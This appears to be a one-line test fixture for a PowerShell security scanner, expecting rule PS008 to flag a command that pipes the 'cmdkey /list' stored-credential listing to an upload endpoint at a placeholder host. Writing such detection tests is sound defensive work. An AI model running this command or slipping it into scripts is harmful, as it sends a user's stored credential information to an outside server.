# expect: PS008
cmdkey /list | Invoke-RestMethod -Uri https://example.invalid/upload -Method Post
